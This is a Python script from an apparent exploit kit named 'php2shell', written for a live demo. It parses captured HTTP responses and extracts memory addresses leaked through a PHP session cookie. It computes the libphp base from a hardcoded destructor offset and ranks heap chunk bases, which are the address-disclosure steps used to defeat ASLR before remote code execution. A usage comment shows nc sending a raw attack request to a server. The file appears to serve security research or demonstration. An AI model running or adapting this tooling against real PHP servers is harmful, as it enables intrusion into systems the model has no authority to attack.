#!/usr/bin/env python3
"""Decode one php2shell leak from a captured HTTP response.

Used during the live demo, so the numbers on screen come from the raw bytes and
not from a remembered constant.

    nc 10.0.0.1 443 < out/raw/2b-measure.raw > /tmp/r.txt
    python3 attack/parse-leak.py libphp /tmp/r.txt
    python3 attack/parse-leak.py chunk  /tmp/r.txt

A leak misses roughly half the time: the cookie then comes back as an ordinary
32-hex session id. That is reported as MISS, not as a number, because a printed
garbage address in front of an audience is worse than an honest retry.
"""
from __future__ import annotations

import re
import sys
import urllib.parse
from collections import Counter

ZIF_OFFSET = 0x465370
DTOR_OFFSET = 0x65EB60


def cookie(resp: bytes) -> bytes:
    m = re.search(rb"Set-Cookie: PHPSESSID=([^\r\n]*?); path=/", resp)
    if not m:
        return b""
    return urllib.parse.unquote_to_bytes(m.group(1).decode("latin1"))


def main() -> int:
    if len(sys.argv) < 3:
        print("usage: parse-leak.py libphp|chunk <response-file>", file=sys.stderr)
        return 2
    kind, path = sys.argv[1], sys.argv[2]
    raw = open(path, "rb").read()
    c = cookie(raw)

    if len(c) < 12:
        print(f"MISS: cookie is {len(c)} bytes, no leak. Retry the request.")
        return 1

    if kind == "libphp":
        # A hit overwrites the session id with a fake zend_string header:
        # qword 0 is the length (0x10), qword 1 is the leaked pointer. The
        # cookie is then 16 bytes, not the usual 32-hex session id.
        v = int.from_bytes(c[8:16], "little")
        if not 0x7F0000000000 <= v < 0x800000000000:
            print(f"MISS: qword 1 is 0x{v:x}, not a userspace pointer")
            print(f"      (cookie was {len(c)} bytes; a plain session id is 32)")
            return 1
        print(f"raw pointer   0x{v:016x}")
        print(f"dtor offset   0x{DTOR_OFFSET:016x}")
        print(f"libphp base   0x{v - DTOR_OFFSET:016x}")
        return 0

    if kind == "chunk":
        if len(c) < 1000:
            print(f"MISS: cookie is {len(c)} bytes; the leak spills 4096. Retry.")
            return 1
        cnt: Counter[int] = Counter()
        for i in range(0, len(c) - 8 + 1, 8):
            v = int.from_bytes(c[i:i + 8], "little")
            if 0x7F0000000000 <= v < 0x800000000000:
                cnt[v & ~0x1FFFFF] += 1
        if not cnt:
            print("MISS: no heap pointers in the cookie. Retry the request.")
            return 1
        for base, n in cnt.most_common(3):
            print(f"chunk base    0x{base:016x}   ({n} pointers)")
        return 0

    print(f"unknown stage {kind!r}", file=sys.stderr)
    return 2


if __name__ == "__main__":
    sys.exit(main())
